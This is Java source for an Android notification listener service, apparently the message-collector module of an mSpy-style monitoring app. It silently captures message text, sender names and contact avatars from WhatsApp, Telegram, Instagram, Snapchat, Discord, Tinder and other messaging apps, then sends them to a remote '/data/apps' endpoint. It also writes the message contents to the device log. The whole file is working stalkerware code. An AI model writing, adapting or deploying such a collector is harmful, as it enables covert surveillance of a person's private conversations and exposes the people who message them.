package com.mspy.collector.services;

import android.app.Notification;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.drawable.BitmapDrawable;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.Icon;
import android.os.Build;
import android.os.Bundle;
import android.os.Parcelable;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Base64;
import android.util.Log;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.ByteArrayOutputStream;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Pattern;

/**
 * Serviço dedicado para capturar notificações individuais de apps de mensagem
 * mesmo em segundo plano ou quando o Android agrupa notificações.
 */
public class MspyNotificationListenerService extends NotificationListenerService {
    private static final String TAG = "MSPY_NLS";
    private static final int MAX_CACHE_SIZE = 500;
    private static final Pattern SUMMARY_PATTERN = Pattern.compile(
            "^\\d+\\s+(new\\s+)?(mensagens|messages|conversas|chats|notifica[cç][oõ]es).*",
            Pattern.CASE_INSENSITIVE
    );

    private ApiClient apiClient;
    private ExecutorService executor;

    private static final Set<String> sentCache = Collections.newSetFromMap(
            new LinkedHashMap<String, Boolean>(MAX_CACHE_SIZE + 1, 0.75f, true) {
                @Override
                protected boolean removeEldestEntry(Map.Entry<String, Boolean> eldest) {
                    return size() > MAX_CACHE_SIZE;
                }
            }
    );

    private static final Set<String> sentAvatarCache = Collections.newSetFromMap(
            new LinkedHashMap<String, Boolean>(101, 0.75f, true) {
                @Override
                protected boolean removeEldestEntry(Map.Entry<String, Boolean> eldest) {
                    return size() > 100;
                }
            }
    );

    @Override
    public void onCreate() {
        super.onCreate();
        apiClient = new ApiClient(this);
        executor = Executors.newSingleThreadExecutor();
        Log.d(TAG, "MspyNotificationListenerService iniciado");
    }

    @Override
    public void onDestroy() {
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null || sbn.getPackageName() == null || sbn.getNotification() == null) return;
        String pkg = sbn.getPackageName();
        if (!isMonitored(pkg)) return;

        Notification notification = sbn.getNotification();
        // Ignora resumos de grupo (ex: "6 mensagens de 2 conversas")
        if ((notification.flags & Notification.FLAG_GROUP_SUMMARY) != 0) {
            return;
        }

        Bundle extras = notification.extras;
        if (extras == null) return;

        String avatarBase64 = extractAvatarBase64(notification);
        String defaultSender = resolveDefaultSender(extras);

        // 1. Prioriza MessagingStyle (EXTRA_MESSAGES) para pegar cada mensagem individualmente
        boolean handledMessagingStyle = false;
        Parcelable[] messages = extras.getParcelableArray(Notification.EXTRA_MESSAGES);
        if (messages != null && messages.length > 0) {
            for (Parcelable p : messages) {
                if (!(p instanceof Bundle)) continue;
                Bundle msgBundle = (Bundle) p;
                CharSequence textCs = msgBundle.getCharSequence("text");
                if (textCs == null) continue;
                String text = textCs.toString().trim();
                if (text.length() < 2 || isNoiseText(text)) continue;

                CharSequence senderCs = msgBundle.getCharSequence("sender");
                String sender = (senderCs != null && senderCs.toString().trim().length() > 1)
                        ? senderCs.toString().trim()
                        : defaultSender;
                long ts = msgBundle.getLong("time", sbn.getPostTime() > 0 ? sbn.getPostTime() : System.currentTimeMillis());

                sendMessage(pkg, sender, text, ts, avatarBase64);
                handledMessagingStyle = true;
            }
        }

        if (handledMessagingStyle) return;

        // 2. Fallback: EXTRA_BIG_TEXT / EXTRA_TEXT
        CharSequence bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
        CharSequence text = extras.getCharSequence(Notification.EXTRA_TEXT);
        String messageText = null;
        if (bigText != null && !bigText.toString().trim().isEmpty()) {
            messageText = bigText.toString().trim();
        } else if (text != null && !text.toString().trim().isEmpty()) {
            messageText = text.toString().trim();
        }

        if (messageText == null || messageText.length() < 2 || isNoiseText(messageText)) {
            return;
        }

        String sender = defaultSender;
        if (isInvalidName(sender) && messageText.contains(":")) {
            int idx = messageText.indexOf(':');
            String possibleSender = messageText.substring(0, idx).trim();
            String possibleBody = messageText.substring(idx + 1).trim();
            if (!isInvalidName(possibleSender) && possibleBody.length() >= 2) {
                sender = possibleSender;
                messageText = possibleBody;
            }
        }

        long ts = sbn.getPostTime() > 0 ? sbn.getPostTime() : System.currentTimeMillis();
        sendMessage(pkg, sender, messageText, ts, avatarBase64);
    }

    private String resolveDefaultSender(Bundle extras) {
        CharSequence convTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE);
        if (convTitle != null && !isInvalidName(convTitle.toString())) {
            return convTitle.toString().trim();
        }
        CharSequence title = extras.getCharSequence(Notification.EXTRA_TITLE);
        if (title != null && !isInvalidName(title.toString())) {
            return title.toString().trim();
        }
        return "Desconhecido";
    }

    private void sendMessage(String pkg, String sender, String messageText, long timestamp, String avatarBase64) {
        String safeSender = isInvalidName(sender) ? "Desconhecido" : sender.trim();
        // Deduplica por janela de 60s para evitar eco imediato
        long minuteBucket = timestamp / 60_000L;
        String cacheKey = pkg + ":" + safeSender + ":" + messageText + ":" + minuteBucket;
        synchronized (sentCache) {
            if (sentCache.contains(cacheKey)) return;
            sentCache.add(cacheKey);
        }

        String resolvedApp = appName(pkg);
        JsonObject payload = new JsonObject();
        payload.addProperty("app_name", resolvedApp);
        payload.addProperty("package_name", pkg);
        payload.addProperty("contact_name", safeSender);
        payload.addProperty("sender", safeSender);
        payload.addProperty("text_content", messageText);
        payload.addProperty("timestamp", timestamp);
        payload.addProperty("direction", "incoming");

        if (avatarBase64 != null && !avatarBase64.isEmpty() && !"Desconhecido".equals(safeSender)) {
            String avatarKey = resolvedApp + ":" + safeSender;
            boolean shouldSend;
            synchronized (sentAvatarCache) {
                shouldSend = !sentAvatarCache.contains(avatarKey);
                if (shouldSend) sentAvatarCache.add(avatarKey);
            }
            if (shouldSend) {
                payload.addProperty("avatar_base64", avatarBase64);
            }
        }

        Log.d(TAG, "NLS capturou " + resolvedApp + " (" + safeSender + "): " + messageText);
        if (executor != null && apiClient != null) {
            executor.execute(() -> apiClient.sendData("/data/apps", payload));
        }
    }

    private String extractAvatarBase64(Notification notification) {
        if (notification == null) return null;
        try {
            Bitmap bmp = null;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Icon largeIcon = notification.getLargeIcon();
                if (largeIcon != null) {
                    Drawable drawable = largeIcon.loadDrawable(this);
                    if (drawable instanceof BitmapDrawable) {
                        bmp = ((BitmapDrawable) drawable).getBitmap();
                    } else if (drawable != null) {
                        int w = Math.max(1, Math.min(96, drawable.getIntrinsicWidth() > 0 ? drawable.getIntrinsicWidth() : 96));
                        int h = Math.max(1, Math.min(96, drawable.getIntrinsicHeight() > 0 ? drawable.getIntrinsicHeight() : 96));
                        Bitmap out = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888);
                        Canvas canvas = new Canvas(out);
                        drawable.setBounds(0, 0, w, h);
                        drawable.draw(canvas);
                        bmp = out;
                    }
                }
            }
            if (bmp == null && notification.extras != null) {
                Object extraIcon = notification.extras.get(Notification.EXTRA_LARGE_ICON);
                if (extraIcon instanceof Bitmap) {
                    bmp = (Bitmap) extraIcon;
                }
            }
            if (bmp == null) return null;

            int maxDim = 96;
            int w = bmp.getWidth();
            int h = bmp.getHeight();
            if (w <= 0 || h <= 0) return null;
            if (w > maxDim || h > maxDim) {
                float scale = Math.min((float) maxDim / w, (float) maxDim / h);
                bmp = Bitmap.createScaledBitmap(bmp, Math.max(1, Math.round(w * scale)), Math.max(1, Math.round(h * scale)), true);
            }
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 75, baos);
            return "data:image/jpeg;base64," + Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean isMonitored(String pkg) {
        String lower = pkg.toLowerCase();
        return lower.contains("whatsapp")
                || lower.contains("telegram")
                || lower.contains("instagram")
                || lower.contains("messenger")
                || lower.contains("facebook.orca")
                || lower.contains("snapchat")
                || lower.contains("discord")
                || lower.contains("viber")
                || lower.contains("line")
                || lower.contains("tiktok")
                || lower.contains("tinder");
    }

    private String appName(String pkg) {
        String lower = pkg.toLowerCase();
        if (lower.contains("whatsapp")) return "WhatsApp";
        if (lower.contains("telegram")) return "Telegram";
        if (lower.contains("instagram")) return "Instagram";
        if (lower.contains("messenger") || lower.contains("facebook.orca")) return "Facebook";
        if (lower.contains("snapchat")) return "Snapchat";
        if (lower.contains("discord")) return "Discord";
        if (lower.contains("viber")) return "Viber";
        if (lower.contains("line")) return "Line";
        if (lower.contains("tiktok")) return "TikTok";
        if (lower.contains("tinder")) return "Tinder";
        return pkg;
    }

    private boolean isInvalidName(String name) {
        if (name == null) return true;
        String t = name.trim();
        if (t.length() < 2 || t.matches("^\\d+$")) return true;
        String lower = t.toLowerCase();
        return lower.equals("whatsapp")
                || lower.equals("whatsapp business")
                || lower.equals("instagram")
                || lower.equals("telegram")
                || lower.equals("messenger")
                || lower.equals("desconhecido")
                || lower.equals("unknown");
    }

    private boolean isNoiseText(String text) {
        String t = text.trim();
        if (t.length() < 2 || SUMMARY_PATTERN.matcher(t).matches()) return true;
        String lower = t.toLowerCase();
        return lower.contains("verificando mensagens novas")
                || lower.contains("checking for new messages")
                || lower.contains("backup em andamento")
                || lower.contains("ligação recebida")
                || lower.contains("chamada em andamento")
                || lower.equals("digitando...")
                || lower.equals("typing...")
                || lower.equals("online");
    }
}
